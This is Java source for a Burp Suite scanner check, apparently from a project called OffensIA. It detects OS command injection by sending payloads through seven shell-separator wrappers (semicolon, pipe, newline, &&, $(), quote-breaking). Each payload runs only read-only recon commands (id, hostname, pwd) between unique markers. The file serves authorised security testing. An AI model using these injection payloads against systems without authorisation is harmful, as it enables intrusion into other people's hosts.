package com.offensia.burp.checks;

import burp.api.montoya.core.ByteArray;
import burp.api.montoya.http.Http;
import burp.api.montoya.http.message.HttpRequestResponse;
import burp.api.montoya.http.message.responses.HttpResponse;
import burp.api.montoya.scanner.AuditResult;
import burp.api.montoya.scanner.audit.insertionpoint.AuditInsertionPoint;
import burp.api.montoya.scanner.audit.issues.AuditIssue;
import burp.api.montoya.scanner.audit.issues.AuditIssueConfidence;
import burp.api.montoya.scanner.audit.issues.AuditIssueSeverity;
import burp.api.montoya.scanner.scancheck.ActiveScanCheck;

import java.util.List;
import java.util.function.BiFunction;

/**
 * Benign OS command-injection recon, ported from OffensIA's rce-recon. On an
 * in-band command-injection point it runs ONLY read-only reconnaissance
 * (identity, hostname, working directory) wrapped in unique markers — no writes,
 * no deletes, no shell. A marker round-trip proves code execution.
 */
public class CommandInjectionRecon implements ActiveScanCheck {

    private static final List<BiFunction<String, String, String>> WRAPPERS = List.of(
            (base, cmd) -> base + "; " + cmd,
            (base, cmd) -> base + " | " + cmd,
            (base, cmd) -> base + "\n" + cmd,
            (base, cmd) -> base + " && " + cmd,
            (base, cmd) -> base + "$(" + cmd + ")",
            (base, cmd) -> base + "' ; " + cmd + " ; '",
            (base, cmd) -> base + "\" ; " + cmd + " ; \"");

    @Override
    public String checkName() {
        return "OffensIA OS command injection (benign recon)";
    }

    @Override
    public AuditResult doCheck(HttpRequestResponse baseRequestResponse, AuditInsertionPoint insertionPoint, Http http) {
        String nonce = String.format("%08x", new java.util.Random().nextInt());
        String start = "o4x" + nonce + "START";
        String end = "o4x" + nonce + "END";
        String recon = String.join("; ",
                "echo " + start,
                "id",
                "echo HOST=$(hostname 2>/dev/null)",
                "echo CWD=$(pwd 2>/dev/null)",
                "echo " + end);

        String baseValue = insertionPoint.baseValue();
        for (BiFunction<String, String, String> wrapper : WRAPPERS) {
            String payload = wrapper.apply(baseValue, recon);
            HttpRequestResponse result = http.sendRequest(
                    insertionPoint.buildHttpRequestWithPayload(ByteArray.byteArray(payload)));
            HttpResponse response = result.response();
            if (response == null) continue;
            String body = response.bodyToString();
            int from = body.indexOf(start);
            int to = from < 0 ? -1 : body.indexOf(end, from + start.length());
            if (from >= 0 && to > from) {
                String evidence = body.substring(from + start.length(), to).trim();
                if (evidence.length() > 1500) evidence = evidence.substring(0, 1500);
                AuditIssue issue = AuditIssue.auditIssue(
                        "OS command injection (benign RCE recon) in " + insertionPoint.name(),
                        "Read-only commands executed on the host via the `" + insertionPoint.name()
                                + "` insertion point and their output returned in-band. Only reconnaissance was run "
                                + "(identity, hostname, working directory) — no writes, deletes or shell.\n\n"
                                + "Recovered host context:\n" + evidence,
                        "Never pass user input to a shell; use parameterised process APIs with an allow-list.",
                        baseRequestResponse.request().url(),
                        AuditIssueSeverity.HIGH, AuditIssueConfidence.CERTAIN,
                        "Confirmed remote code execution via OS command injection.", null,
                        AuditIssueSeverity.HIGH, result);
                return AuditResult.auditResult(issue);
            }
        }
        return AuditResult.auditResult(List.of());
    }
}
